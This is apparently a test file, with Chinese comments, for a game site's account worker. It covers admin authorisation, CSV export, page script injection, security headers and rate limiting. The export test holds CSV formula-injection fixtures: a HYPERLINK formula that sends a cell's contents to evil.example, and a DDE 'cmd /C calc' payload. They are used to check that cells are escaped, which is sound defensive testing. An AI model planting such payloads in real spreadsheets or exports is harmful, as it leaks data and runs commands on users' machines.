  assert.equal((await call(env, 'GET', '/api/me/export')).status, 401);
  await call(env, 'POST', '/api/logout', { cookie: A.cookie });
  assert.equal((await call(env, 'GET', '/api/me', { cookie: A.cookie })).data.user, null);
  assert.equal((await call(env, 'GET', '/api/me', { cookie: B.cookie })).data.user.email, 'amy@example.com');
});

T('管理：只有 cookie 一律 401（就算是管理者的 cookie）；非管理者的 token 403；管理者的 token 才行', async () => {
  const env = newEnv();
  const boss = { sub: '999', email: 'boss@example.com', given_name: '老闆' };
  const player = await signIn(env, amy), bossSession = await signIn(env, boss);
  for (const p of ['/api/admin/users', '/api/admin/export?list=explicit', '/api/admin/export?list=all', '/api/admin/anything']) {
    assert.equal((await call(env, 'GET', p)).status, 401, p + ' 未登入');
    assert.equal((await call(env, 'GET', p, { cookie: player.cookie })).status, 401, p + ' 玩家 cookie');
    assert.equal((await call(env, 'GET', p, { cookie: bossSession.cookie })).status, 401, p + ' 管理者的 cookie 也不行');
    assert.equal((await call(env, 'GET', p, { bearer: await adminCred(amy) })).status, 403, p + ' 非管理者 token');
    assert.equal((await call(env, 'GET', p, { cookie: bossSession.cookie, bearer: await adminCred(amy) })).status, 403);
    assert.equal((await call(env, 'GET', p, { bearer: await adminCred({ ...boss, aud: 'other' }) })).status, 401, p + ' 別的用戶端的 token');
    assert.equal((await call(env, 'GET', p, { bearer: await adminCred({ ...boss, exp: 1 }) })).status, 401, p + ' 過期 token');
    assert.equal((await call(env, 'GET', p, { bearer: 'a.b.c' })).status, 401);
  }
  assert.equal((await call(env, 'POST', '/api/admin/remove', { cookie: bossSession.cookie, body: { id: '111' } })).status, 401);
  assert.equal((await call(env, 'POST', '/api/admin/remove', { bearer: await adminCred(amy), body: { id: '999' } })).status, 403);
  assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 2);
  assert.equal((await call(env, 'GET', '/api/me', { cookie: bossSession.cookie })).data.admin, undefined);
  const tok = await adminCred(boss);
  const r = await call(env, 'GET', '/api/admin/users', { bearer: tok });
  assert.equal(r.status, 200); assert.equal(r.data.users.length, 2); assert.deepEqual(r.data.games.map((g) => g.slug), JSON.parse((await import('node:fs')).readFileSync(new URL('../public/games.json', import.meta.url), 'utf8')).map((g) => g.slug));
  assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: tok })).status, 200, '同一張 token 在有效期內可以重複用於管理頁');
  assert.equal(JSON.stringify(r.data).includes('unsub'), false);
  // 信箱大小寫、多個管理者
  const env2 = newEnv({ ADMIN_EMAILS: ' Boss@Example.com , second@example.com ' });
  assert.equal((await call(env2, 'GET', '/api/admin/users', { bearer: await adminCred(boss) })).status, 200);
  assert.equal((await call(env2, 'GET', '/api/admin/users', { bearer: await adminCred({ sub: '5', email: 'second@example.com' }) })).status, 200);
  const env3 = newEnv({ ADMIN_EMAILS: '' });
  assert.equal((await call(env3, 'GET', '/api/admin/users', { bearer: await adminCred(boss) })).status, 404, '沒有設定管理者信箱：管理功能整個關閉');
  // 移除帳號
  await save(env, player.cookie, 'duvet', { base: 0, data: { a: 1 }, score: 42 });
  const rm = await call(env, 'POST', '/api/admin/remove', { bearer: tok, body: { id: '111' } });
  assert.equal(rm.data.removed, true); assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 1); assert.equal(one(env, 'SELECT COUNT(*) n FROM saves').n, 0);
  assert.equal((await call(env, 'GET', '/api/me', { cookie: player.cookie })).data.user, null);
});

T('管理匯出：三份 CSV 的人剛好對；公式開頭的儲存格被加上單引號；每次匯出留紀錄', async () => {
  const env = newEnv();
  const tok = await adminCred({ sub: '999', email: 'boss@example.com' });
  const people = [
    [{ sub: 'e1', email: 'explicit1@example.com', given_name: '=HYPERLINK("https://evil.example/?"&B2,"點我")' }, true],
    [{ sub: 'e2', email: '+1@evil.example', given_name: '@SUM(1+1)*cmd|\' /C calc\'!A0' }, true],
    [{ sub: 'n1', email: 'notice1@example.com', given_name: '-2+3' }, false],
    [{ sub: 'n2', email: 'notice2@example.com', given_name: '小明, "阿明"' }, false],
    [{ sub: 'o1', email: 'off1@example.com', given_name: 'Off One' }, true],
    [{ sub: 'o2', email: 'off2@example.com', given_name: '\tTab' }, false],
  ];
  const cookies = {};
  for (const [c, tick] of people) cookies[c.sub] = (await signIn(env, c, { marketing: tick })).cookie;
  for (const id of ['o1', 'o2']) await call(env, 'POST', '/api/marketing', { cookie: cookies[id], body: { state: 'off', ver: '3' } });
  await save(env, cookies.e1, 'duvet', { base: 0, data: { total: 1234 }, score: 1234 });
  const get = async (list) => { const r = await call(env, 'GET', '/api/admin/export?list=' + list, { bearer: tok }); assert.equal(r.status, 200); return r; };
  const emails = (text) => ['explicit1@', '+1@evil', 'notice1@', 'notice2@', 'off1@', 'off2@'].filter((e) => text.includes(e));

  const ex = await get('explicit');
  assert.match(ex.headers.get('content-type'), /text\/csv/); assert.match(ex.headers.get('content-disposition'), /attachment; filename="explicit-\d{4}-\d\d-\d\d\.csv"/); assert.equal(ex.headers.get('cache-control'), 'no-store');
  assert.equal(ex.text.charCodeAt(0), 0xfeff);
  assert.deepEqual(emails(ex.text), ['explicit1@', '+1@evil']); assert.equal(ex.text.trim().split('\r\n').length, 3);
  assert.match(ex.text.split('\r\n')[0], /行銷狀態/);
  const co = await get('contact');
  assert.deepEqual(emails(co.text), ['explicit1@', '+1@evil', 'notice1@', 'notice2@']); assert.equal(co.text.trim().split('\r\n').length, 5);
  assert.match(co.text, /\/api\/unsub\?t=[a-f0-9]{32}/);
  const all = await get('all');
  assert.equal(emails(all.text).length, 6); assert.match(all.text, /已拒絕/); assert.match(all.text, /未拒絕/); assert.match(all.text, /明確同意/); assert.match(all.text, /,1234,/);
  // 公式注入：危險開頭的儲存格都以 "' 開頭
  assert.ok(all.text.includes('"\'=HYPERLINK(""https://evil.example/?""&B2,'));   // 名字在登入時已截成 40 個字
  assert.ok(all.text.includes('"\'+1@evil.example"')); assert.ok(all.text.includes('"\'@SUM(1+1)')); assert.ok(all.text.includes('"\'-2+3"')); assert.ok(all.text.includes('"\'\tTab"'));
  assert.ok(all.text.includes('"小明, ""阿明"""'));
  for (const line of [ex.text, co.text, all.text].join('\r\n').split('\r\n')) for (const cell of line.split(/,(?=")/)) assert.doesNotMatch(cell, /^"[=+\-@\t\r]/, 'unescaped: ' + cell);
  assert.equal((await call(env, 'GET', '/api/admin/export?list=nope', { bearer: tok })).status, 400);
  assert.deepEqual(sql(env, "SELECT email, source FROM consent_log WHERE action='export' ORDER BY id").map((r) => r.email + ' ' + r.source), ['boss@example.com explicit:2', 'boss@example.com contact:4', 'boss@example.com all:6']);
  // 名字最長 40 個字
  await signIn(env, { sub: 'long', email: 'long@example.com', given_name: 'x'.repeat(200) });
  assert.equal(one(env, "SELECT name FROM users WHERE id='long'").name.length, 40);
});

T('自動插入 account.js：只有 games.json 裡的遊戲頁會被插入、只插一次；其他路徑完全不動；標頭保留', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sa-inject-'));
  const page = (body) => '<!DOCTYPE html>\n<html lang="zh-Hant">\n<head>\n<meta charset="utf-8">\n<title>t</title>\n<script>var early=1</script>\n</head>\n<body>' + body + '</body></html>';
  const put = (rel, text) => { fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true }); fs.writeFileSync(path.join(root, rel), text); };
  put('games.json', JSON.stringify([{ slug: 'g-plain', intro: false, title: '純遊戲 & <測試>', desc: '第一句話。第二句不要。', art: '/icons/g-plain.svg' }, { slug: 'g-seo', intro: false, title: 'SEO', short: 'SEO 短名', hold: '橫式', start: false }, { slug: 'g-hasstart' }, { slug: 'g-tuned', start: false, account: { keys: ['k1', 'k"2'], score: 'total,drops', home: 'bottom-left:52', chip: 'none', reward: '500 枚<金幣>', other: 'x' } },
    { slug: 'g-static', intro: false, start: false }, { slug: 'g-dynamic', intro: false, start: false }, { slug: 'g-nohead', intro: false, start: false }, { slug: 'g-missing' }, { slug: 'g-data' }]));
  // SEO 工具處理過的頁面：<head> 裡有用註解標出來的區塊、<title> 被改寫、<body> 開頭有 noscript
  const seoPage = '<!DOCTYPE html>\n<html lang="zh-Hant">\n<head>\n<!-- seo:start -->\n<meta name="description" content="x">\n<link rel="canonical" href="https://play.suising.com/g-seo">\n<!-- seo:end -->\n<meta charset="utf-8">\n<title>SEO 標題</title>\n</head>\n<body><noscript><p>介紹</p></noscript><script>game()</script></body></html>';
  put('g-seo/index.html', seoPage); put('g-hasstart/index.html', page('x').replace('<title>', '<script src="/start.js" data-game="g-hasstart"></script><title>'));
  put('index.html', page('home <a href="/g-plain">go</a>')); put('admin/index.html', page('admin')); put('privacy/index.html', page('privacy')); put('about/index.html', page('not a game'));
  put('g-plain/index.html', page('<a href="/">回遊樂場</a><script>game()</script>')); put('g-plain/extra.html', page('sub page')); put('g-tuned/index.html', page('tuned'));
  put('g-static/index.html', page('x').replace('<title>', '<script src="/account.js" data-game="g-static" data-keys="k"></script><title>'));
  put('g-dynamic/index.html', page("<script>var sc=document.createElement('script');sc.src='/account.js';document.body.appendChild(sc)</script>"));
  put('g-nohead/index.html', '<!doctype html><title>x</title><p>no head tag</p><script>go()</script>'); put('g-data/index.html', page('x')); put('g-data.json', '{"a":1}');
  put('account.js', '// stub'); put('_headers', fs.readFileSync(path.join(ROOT, '_headers'), 'utf8'));
  resetGameListCache(); const env = makeEnv(root);
  const get = async (p, headers = {}) => { const res = await worker.fetch(new Request(ORIGIN + p, { headers }), env); return { res, status: res.status, text: await res.text(), h: res.headers }; };
  const count = (t) => (t.match(/\/account\.js/g) || []).length;

  let r = await get('/g-plain');
  assert.equal(r.status, 200); assert.equal(count(r.text), 1);
  const A = '<script src="/account.js" data-game="g-plain" data-auto="1"></script>', S = '<script src="/start.js" data-game="g-plain" data-title="純遊戲 &amp; &lt;測試&gt;" data-tagline="第一句話。" data-icon="/icons/g-plain.svg" data-auto="1"></script>';
  const N = '<script src="/nav.js" data-game="g-plain"></script>', SD = '<script src="/sound.js" data-game="g-plain" data-music="auto"></script>';
  assert.ok(r.text.includes('<head>\n' + N + '\n' + SD + '\n' + A + '\n' + S + '\n<meta charset="utf-8">'), '緊接在 <head> 後面：nav.js（一定第一個）→ sound.js → account.js → start.js\n' + r.text.slice(0, 500));
  assert.ok(r.text.indexOf('<script') === r.text.indexOf(N), 'nav.js 是整頁第一支 script');
  assert.ok(r.text.indexOf('/start.js') < r.text.indexOf('var early=1')); assert.equal((r.text.match(/\/start\.js/g) || []).length, 1);
  assert.equal(r.text.replace('\n' + N + '\n' + SD + '\n' + A + '\n' + S, ''), fs.readFileSync(path.join(root, 'g-plain/index.html'), 'utf8'), '其餘內容一個字都沒變');
  assert.equal(r.h.get('content-type'), 'text/html; charset=utf-8', '編碼寫在標頭裡（插入的標籤排在 <meta charset> 前面）');
  assert.equal(count((await get('/g-plain/')).text), 1, '結尾有斜線也一樣');
  assert.equal(injectHead(r.text, '<script src="/account.js"></script>', '/account.js'), r.text, '已經插過的不會再插');
  const twice = await get('/g-plain'); assert.equal(twice.text, r.text);
  // 標頭：_headers 的 CSP 只有一份、快取設定保留、沒有錯的 content-length、ETag 是我們自己的
  const direct = await env.ASSETS.fetch(new Request(ORIGIN + '/g-plain'));
  assert.equal(r.h.get('content-security-policy'), direct.headers.get('content-security-policy')); assert.match(r.h.get('content-security-policy'), /^default-src 'self'/); assert.equal(r.h.get('content-security-policy').includes(', default-src'), false);
  assert.equal(r.h.get('cache-control'), direct.headers.get('cache-control')); assert.equal(r.h.get('x-content-type-options'), 'nosniff'); assert.match(r.h.get('content-type'), /text\/html/);
  assert.ok(!r.h.get('content-length') || Number(r.h.get('content-length')) === Buffer.byteLength(r.text));
  assert.match(r.h.get('etag'), /^"sa-[a-f0-9]{20}"$/);
  const again = await get('/g-plain', { 'if-none-match': r.h.get('etag') }); assert.equal(again.status, 304); assert.equal(again.text, '');
  assert.equal((await get('/g-plain', { 'if-none-match': '"something-else"' })).status, 200);

  r = await get('/g-tuned');   // games.json 的 account 欄位 → data- 屬性（有跳脫；不認得的欄位忽略）
  assert.ok(r.text.includes('<script src="/account.js" data-game="g-tuned" data-auto="1" data-keys="k1,k&quot;2" data-score="total,drops" data-home="bottom-left:52" data-chip="none" data-reward="500 枚&lt;金幣&gt;"></script>'), r.text.slice(0, 400));
  assert.notEqual(r.h.get('etag'), (await get('/g-plain')).h.get('etag'));
  for (const g of ['g-static', 'g-dynamic']) {   // 已經自己接了 account.js：那一支不重複插入；nav.js 和 sound.js 照樣插
    r = await get('/' + g); const own = fs.readFileSync(path.join(root, g, 'index.html'), 'utf8');
    assert.equal(r.text.replace('\n<script src="/nav.js" data-game="' + g + '"></script>\n<script src="/sound.js" data-game="' + g + '" data-music="auto"></script>', ''), own, g + '：已經自己接了，不重複插入');
    assert.equal(count(r.text), 1);
  }
  r = await get('/g-nohead'); assert.equal(count(r.text), 1); assert.ok(r.text.startsWith('<!doctype html>\n<script src="/nav.js" data-game="g-nohead"></script>\n<script src="/sound.js" data-game="g-nohead" data-music="auto"></script>\n<script src="/account.js" data-game="g-nohead" data-auto="1"></script><title>'));
  // SEO 區塊：插入點在 <head> 正後面、區塊之前，區塊本身原封不動；"start": false 就不插 start.js
  r = await get('/g-seo');
  assert.ok(r.text.includes('<head>\n<script src="/nav.js" data-game="g-seo" data-title="SEO 短名" data-nav="side"></script>\n<script src="/sound.js" data-game="g-seo" data-music="auto"></script>\n<script src="/account.js" data-game="g-seo" data-auto="1"></script>\n<!-- seo:start -->\n<meta name="description" content="x">\n<link rel="canonical" href="https://play.suising.com/g-seo">\n<!-- seo:end -->'), r.text.slice(0, 400));
  assert.equal(r.text.includes('/start.js'), false); assert.equal((r.text.match(/<title>/g) || []).length, 1); assert.ok(r.text.includes('<body><noscript><p>介紹</p></noscript>'));
  r = await get('/g-hasstart'); assert.equal((r.text.match(/\/start\.js/g) || []).length, 1, '頁面自己已經有 start.js：不重複'); assert.equal(count(r.text), 1);
  assert.equal((await get('/g-missing')).status, 404, '清單裡有、但檔案不存在：照原樣回 404');
  // 首頁、管理頁、隱私頁、下載頁：只插 account.js 一支（圓形帳號按鈕每一頁都有），沒有 data-game、沒有 nav.js／sound.js／start.js；其餘內容不變；ETag 是我們自己的
  put('downloads/index.html', page('downloads')); put('home2/index.html', page('x'));
  for (const p of ['/', '/privacy', '/downloads']) {
    r = await get(p); const own = fs.readFileSync(path.join(root, p === '/' ? 'index.html' : p.slice(1) + '/index.html'), 'utf8');
    assert.equal(r.status, 200, p); assert.equal(count(r.text), 1, p + '：插一次'); assert.ok(r.text.includes('<head>\n<script src="/account.js"></script>\n<meta charset="utf-8">'), p + '：緊接在 <head> 後面');
    assert.equal(r.text.replace('\n<script src="/account.js"></script>', ''), own, p + '：其餘內容一個字都沒變'); assert.equal(/data-auto|data-game|\/(nav|sound|start)\.js/.test(r.text), false, p + '：只有 account.js');
    assert.match(r.h.get('etag'), /^"sa-[a-f0-9]{20}"$/, p); assert.ok(!r.h.get('content-length') || Number(r.h.get('content-length')) === Buffer.byteLength(r.text));
    const d0 = await env.ASSETS.fetch(new Request(ORIGIN + p)); assert.equal(r.h.get('content-security-policy'), d0.headers.get('content-security-policy'), p + '：CSP 還是 _headers 那一份'); assert.equal(r.h.get('cache-control'), d0.headers.get('cache-control'), p + '：快取設定保留');
    const nm = await get(p, { 'if-none-match': r.h.get('etag') }); assert.equal(nm.status, 304, p); assert.equal(nm.text, '');
    assert.equal((await get(p, { 'if-none-match': 'W/' + r.h.get('etag') + ', "x"' })).status, 304, p + '：If-None-Match 是一串、帶 W/ 也認得'); assert.equal((await get(p, { 'if-none-match': '"something-else"' })).status, 200);
    assert.equal(count((await get(p)).text), 1);
  }
  assert.equal((await get('/admin')).status, 404, '遊戲主機上沒有管理頁（管理頁只在 ADMIN_HOST 上，見下面「管理主機」那一組）');
  assert.equal(await serveWithAccount(new Request(ORIGIN + '/', { method: 'POST' }), env), null);
  // 頁面自己已經接了 account.js（線上的首頁最下面有那一行）：原樣送出，不重複；304 照樣會回
  const ownHome = page('home <script src="/account.js"></script>'); put('index.html', ownHome);
  r = await get('/'); assert.equal(r.text, ownHome, '首頁自己接了：一個字都不動'); assert.equal(count(r.text), 1);
  put('index.html', page('home <a href="/g-plain">go</a>'));
  // 其他不是遊戲頁的一律不動
  for (const p of ['/about', '/home2', '/g-plain/extra', '/account.js', '/games.json', '/g-data.json']) {
    r = await get(p); assert.equal(r.status, 200, p); assert.equal(r.text.includes('data-auto'), false, p + ' 不該被插入'); assert.equal(/\/(nav|sound)\.js/.test(r.text), false, p + ' 不該被插入 nav.js／sound.js');
    assert.equal(await serveWithAccount(new Request(ORIGIN + p), env), null, p + '：serveWithAccount 要回傳 null，讓原本的路由處理');
  }
  assert.equal(await serveWithAccount(new Request(ORIGIN + '/g-plain', { method: 'POST' }), env), null);
  assert.equal(await serveWithAccount(new Request(ORIGIN + '/ws/room1'), env), null); assert.equal(await handleAccount(new Request(ORIGIN + '/g-plain'), env), null); assert.equal(await handleAccount(new Request(ORIGIN + '/ws/room1'), env), null);
  assert.ok((await handleAccount(new Request(ORIGIN + '/api/status'), env)) instanceof Response);
  // ASSETS 的回應沒有帶到 _headers 的 CSP 時（線上環境不確定），worker 自己補同一份
  fs.rmSync(path.join(root, '_headers')); const bare = makeEnv(root);
  const b = await worker.fetch(new Request(ORIGIN + '/g-plain'), bare);
  const rule = fs.readFileSync(path.join(ROOT, '_headers'), 'utf8').split('\n').find((l, i, a) => a.slice(0, i).some((x) => x.trim() === '/*') && /^\s+Content-Security-Policy:/.test(l)).replace(/^\s+Content-Security-Policy:\s*/, '').trim();
  assert.equal(b.headers.get('content-security-policy'), rule, 'worker 裡的備用 CSP 要和 public/_headers 的 /* 規則一字不差');
  assert.equal(b.headers.get('x-content-type-options'), 'nosniff'); assert.equal(b.headers.get('referrer-policy'), 'strict-origin-when-cross-origin');
  // 首頁、隱私頁、下載頁也一樣會補（以前只有遊戲頁會補，這幾頁在 _headers 沒套用時完全沒有 CSP）
  for (const p of ['/', '/privacy', '/downloads']) { const x = await worker.fetch(new Request(ORIGIN + p), bare); assert.equal(x.headers.get('content-security-policy'), rule, p + '：備用 CSP'); assert.equal(x.headers.get('x-content-type-options'), 'nosniff'); assert.equal(x.headers.get('strict-transport-security'), 'max-age=31536000'); assert.equal(x.headers.get('x-frame-options'), 'DENY'); }
  // _headers 的 /* 規則和 worker 的備用標頭是同一組（HSTS、X-Frame-Options 也是）
  const withRules = await worker.fetch(new Request(ORIGIN + '/g-plain'), env);
  for (const k of ['strict-transport-security', 'x-frame-options', 'x-content-type-options', 'referrer-policy']) assert.equal(withRules.headers.get(k), b.headers.get(k), k + '：_headers 和備用的要一樣');
  fs.rmSync(root, { recursive: true, force: true }); resetGameListCache();
});

T('流量限制：/api/login、/api/me、/api/unsub 依 IP（和登入狀態）限次數，被擋的請求不碰資料庫', async () => {
  const env = newEnv();
  const seen = []; const prep = env.DB.prepare; env.DB.prepare = (x) => { seen.push(x); return prep(x); };
  const from = (ip) => ({ 'cf-connecting-ip': ip });
  let codes = []; for (let i = 0; i < 25; i++) codes.push((await call(env, 'POST', '/api/login', { headers: from('203.0.113.1'), body: { credential: 'a.b.c' } })).status);
  assert.deepEqual([codes.filter((c) => c === 401).length, codes.filter((c) => c === 429).length], [20, 5], '登入：每個 IP 每分鐘 20 次');
  const blocked = await call(env, 'POST', '/api/login', { headers: from('203.0.113.1'), body: { credential: await fakeCredential(amy) } });
  assert.equal(blocked.status, 429); assert.equal(blocked.data.error, 'rate_limited'); assert.ok(blocked.data.retryAfter >= 1 && blocked.data.retryAfter <= 60);
  assert.equal((await call(env, 'POST', '/api/login', { headers: from('203.0.113.2'), body: { credential: await fakeCredential(amy) } })).status, 200, '別的 IP 不受影響');
  seen.length = 0; codes = []; for (let i = 0; i < 250; i++) codes.push((await call(env, 'GET', '/api/me', { headers: from('203.0.113.3') })).status);
  assert.deepEqual([codes.filter((c) => c === 200).length, codes.filter((c) => c === 429).length], [240, 10], '/api/me：每個 IP 每分鐘 240 次');
  assert.equal(seen.length, 240, '被擋掉的請求一次資料庫查詢都沒有');
  codes = []; for (let i = 0; i < 35; i++) codes.push((await call(env, 'GET', '/api/unsub?t=' + 'a'.repeat(32), { headers: from('203.0.113.4') })).status);
  assert.deepEqual([codes.filter((c) => c === 200).length, codes.filter((c) => c === 429).length], [30, 5], '取消訂閱：每個 IP 每分鐘 30 次');
  // 同一個登入狀態（cookie）也有上限，換 IP 也一樣
  const { cookie } = await signIn(env, { sub: 'rl', email: 'rl@example.com' });
  codes = []; for (let i = 0; i < 125; i++) codes.push((await call(env, 'GET', '/api/me?game=duvet', { cookie, headers: from('198.51.100.' + (i % 200)) })).status);
  assert.deepEqual([codes.filter((c) => c === 200).length, codes.filter((c) => c === 429).length], [120, 5]);
  // 過了一分鐘就恢復
  const realNow = Date.now; Date.now = () => realNow() + 61000;
  try { assert.equal((await call(env, 'GET', '/api/me', { headers: from('203.0.113.3') })).status, 200); } finally { Date.now = realNow; }
  env.DB.prepare = prep;
});

T('流量限制的記憶體表：滿了只丟過期的和最久沒用到的，不會整個清空（灌假 IP 洗不掉正在被限制的那一筆）', async () => {
  const env = newEnv(); const dbg = rateLimitDebug(); dbg.clear();
  const from = (ip) => ({ 'cf-connecting-ip': ip });
  for (let i = 0; i < 21; i++) await call(env, 'POST', '/api/login', { headers: from('203.0.113.77'), body: { credential: 'a.b.c' } });
  assert.equal((await call(env, 'POST', '/api/login', { headers: from('203.0.113.77'), body: { credential: 'a.b.c' } })).status, 429, '這個 IP 已經被限制');
  // 灌進比上限還多的不同 IP；被限制的那個 IP 期間還在繼續試（每 5000 個假 IP 試一次）。時間固定住：這一段在真實世界是幾秒內的事
  const t0 = Date.now(), realNow0 = Date.now; Date.now = () => t0;
  try { for (let i = 0; i < dbg.max + 3000; i++) {
    await call(env, 'GET', '/api/unsub?t=' + 'a'.repeat(32), { headers: from('10.' + ((i >> 16) & 255) + '.' + ((i >> 8) & 255) + '.' + (i & 255)) });
    if (i % 5000 === 0) assert.equal((await call(env, 'POST', '/api/login', { headers: from('203.0.113.77'), body: { credential: 'a.b.c' } })).status, 429);
  } } finally { Date.now = realNow0; }
  assert.ok(dbg.size <= dbg.max, '表不會超過上限：' + dbg.size);
  assert.ok(dbg.size > dbg.max / 2, '也沒有被整個清空：' + dbg.size);
  assert.ok(dbg.has('login', '203.0.113.77'), '正在被限制的那一筆還在');
  assert.equal((await call(env, 'POST', '/api/login', { headers: from('203.0.113.77'), body: { credential: 'a.b.c' } })).status, 429, '灌完之後還是被限制');
  assert.equal(dbg.has('unsub', '10.0.0.0'), false, '最早進來、之後沒再用到的被丟掉了');
  dbg.clear();
});

T('刪除帳號的稽核雜湊：有 AUDIT_PEPPER 時是 HMAC，知道 Google 識別碼也算不出來；同一個密鑰算出來固定；沒設時用備用值（也不是單純的 sha256）', async () => {
  const crypto = await import('node:crypto');
  const plain = (id) => 'del:' + crypto.createHash('sha256').update('deleted:' + id).digest('hex').slice(0, 32);
  const run = async (vars, sub) => { const env = newEnv(vars); const u = await signIn(env, { sub, email: sub + '@example.com' }); await call(env, 'POST', '/api/delete', { cookie: u.cookie });
    return one(env, "SELECT user_id FROM consent_log WHERE action='account_deleted'").user_id; };
  const pepper = 'p'.repeat(40);
  const a = await run({ AUDIT_PEPPER: pepper }, '9001'), b = await run({ AUDIT_PEPPER: pepper }, '9001'), c = await run({ AUDIT_PEPPER: 'q'.repeat(40) }, '9001'), d = await run({}, '9001'), e = await run({ AUDIT_PEPPER: 'short' }, '9001');
  for (const x of [a, c, d]) { assert.match(x, /^del:[a-f0-9]{32}$/); assert.notEqual(x, plain('9001'), '不能是任何人都算得出來的 sha256'); }
  assert.equal(a, b, '同一個密鑰、同一個帳號：雜湊固定（之後對得起來）'); assert.notEqual(a, c, '換了密鑰就不一樣'); assert.notEqual(a, d);
  assert.equal(d, e, '太短的密鑰當作沒設');
  assert.equal(a, 'del:' + crypto.createHmac('sha256', pepper).update('deleted:9001').digest('hex').slice(0, 32));
  assert.notEqual(await run({ AUDIT_PEPPER: pepper }, '9002'), a);
});

T('自動插入 intro.js：排最後一支、介紹寫在屬性裡（有跳脫）、intro 欄位只收認得的、false 不插、設定變了 ETag 跟著變', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sa-inject3-'));
  const put = (rel, text) => { fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true }); fs.writeFileSync(path.join(root, rel), text); };
  const list = [{ slug: 'i-one', title: '一', desc: '說明 "引號" & <b>。', tags: ['a', 'b', 7], rank: 'Reno 指定', rankAll: ['Reno 指定', '台灣下載第1'], rankNote: '補充', hold: '橫式', art: '/icons/i-one.svg', start: false, intro: { before: '#x', icon: true, save: 'k1', other: 'no', countdown: true } },
    { slug: 'i-off', start: false, intro: false }, { slug: 'i-min', rank: '日本下載第2' }];
  put('games.json', JSON.stringify(list)); for (const g of list) put(g.slug + '/index.html', '<!DOCTYPE html>\n<html>\n<head>\n<title>t</title>\n</head>\n<body>x</body></html>');
  put('_headers', fs.readFileSync(path.join(ROOT, '_headers'), 'utf8'));
  resetGameListCache(); const env = makeEnv(root);
  const get = async (p, h = {}) => { const r = await worker.fetch(new Request(ORIGIN + p, { headers: h }), env); return { status: r.status, text: await r.text(), etag: r.headers.get('etag') }; };
  const un = (v) => JSON.parse(v.replace(/&quot;/g, '"').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&'));
  let r = await get('/i-one'); const tag = /<script src="\/intro\.js"[^>]*><\/script>/.exec(r.text)[0];
  assert.ok(r.text.includes('data-auto="1"></script>\n' + tag + '\n<title>'), '四支裡的最後一支、在頁面自己的內容之前');
  assert.deepEqual(un(/data-info="([^"]*)"/.exec(tag)[1]), { t: ['a', 'b'], d: '說明 "引號" & <b>。', r: ['Reno 指定', '台灣下載第1'], n: '補充', h: 1, i: '/icons/i-one.svg' });
  assert.deepEqual(un(/data-cfg="([^"]*)"/.exec(tag)[1]), { before: '#x', save: 'k1', icon: true });
  assert.equal((await get('/i-one', { 'if-none-match': r.etag })).status, 304);
  assert.equal((await get('/i-off')).text.includes('/intro.js'), false);
  const min = (await get('/i-min')).text; assert.ok(min.indexOf('/start.js') < min.indexOf('/intro.js')); assert.equal(min.includes('data-cfg'), false); assert.deepEqual(un(/data-info="([^"]*)"/.exec(min)[1]).r, ['日本下載第2']);
  list[0].desc = '改了'; put('games.json', JSON.stringify(list)); resetGameListCache(); assert.notEqual((await get('/i-one')).etag, r.etag);
  fs.rmSync(root, { recursive: true, force: true }); resetGameListCache();
});

T('自動插入：nav.js／sound.js 的 games.json 設定、每一支各自判斷要不要插、只出現在註解裡的不算', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sa-inject2-'));
  const put = (rel, text) => { fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true }); fs.writeFileSync(path.join(root, rel), text); };
  const page = (head, body = 'x') => '<!DOCTYPE html>\n<html>\n<head>\n<meta charset="utf-8">' + head + '\n</head>\n<body>' + body + '</body></html>';
  put('games.json', JSON.stringify([
    { slug: 'n-default', short: '短名', hold: '直式', start: false },
    { slug: 'n-land', short: '橫的', hold: '橫式', start: false },
    { slug: 'n-off', short: 'x', start: false, nav: false, sound: false },
    { slug: 'n-tuned', short: '短名', hold: '橫式', start: false, nav: { mode: 'top', height: 40, links: 'keep', topbar: 'keep', title: '自訂 "名"' }, sound: { music: false, intensity: 0.4, autoUi: 'off', adopt: false, button: 'top-right:44', idle: 'snore:20', muteKey: 'my-mute', sfxMap: { '.buy': 'coin', '#x<y': 'off' } } },
    { slug: 'n-bad', start: false, nav: { mode: 'weird', height: 999 }, sound: { music: 'polka', intensity: 7, button: '<script>', idle: 'x', muteKey: false } },
    { slug: 'n-comment', start: false }, { slug: 'n-own', start: false }, { slug: 'n-dyn', start: false }]));
  for (const g of ['n-default', 'n-land', 'n-off', 'n-tuned', 'n-bad']) put(g + '/index.html', page(''));
  // 註解裡提到四支的名字（HTML 註解、JS 的 // 和 /* */），還有一段不相干的網址：都不算「已經接了」
  put('n-comment/index.html', page('\n<!-- 之後要加 <script src="/account.js"></script> 和 /nav.js -->\n<script>\n// TODO sc.src=\'/sound.js\'\n/* <script src="/start.js"> 以後再說；x.src = "/nav.js" */\nvar u = "https://example.com/account.js"; // 不是我們的\n</script>'));
  put('n-own/index.html', page('\n<script src="/nav.js" data-game="n-own" data-nav="off"></script>\n<script defer src=\'/sound.js?v=3\' data-music="calm"></script>'));
  put('n-dyn/index.html', page('', '<script>var s=document.createElement("script");s.src="/sound.js";document.head.appendChild(s);var a=document.createElement("script");a.setAttribute("src","/account.js");document.body.appendChild(a)</script>'));
  put('_headers', fs.readFileSync(path.join(ROOT, '_headers'), 'utf8'));
  resetGameListCache(); const env = makeEnv(root);
  const get = async (p) => { const res = await worker.fetch(new Request(ORIGIN + p), env); return { text: await res.text(), etag: res.headers.get('etag'), csp: res.headers.get('content-security-policy') }; };
  const tags = (t) => (t.match(/<script src="\/(nav|sound|account|start)\.js"[^>]*><\/script>/g) || []);
  let r = await get('/n-default');
  assert.deepEqual(tags(r.text), ['<script src="/nav.js" data-game="n-default" data-title="短名"></script>', '<script src="/sound.js" data-game="n-default" data-music="auto"></script>', '<script src="/account.js" data-game="n-default" data-auto="1"></script>']);
  const e0 = r.etag;
  r = await get('/n-land'); assert.equal(tags(r.text)[0], '<script src="/nav.js" data-game="n-land" data-title="橫的" data-nav="side"></script>', 'hold 是橫式 → data-nav="side"');
  r = await get('/n-off'); assert.deepEqual(tags(r.text), ['<script src="/account.js" data-game="n-off" data-auto="1"></script>'], '"nav": false、"sound": false → 那兩支不插');
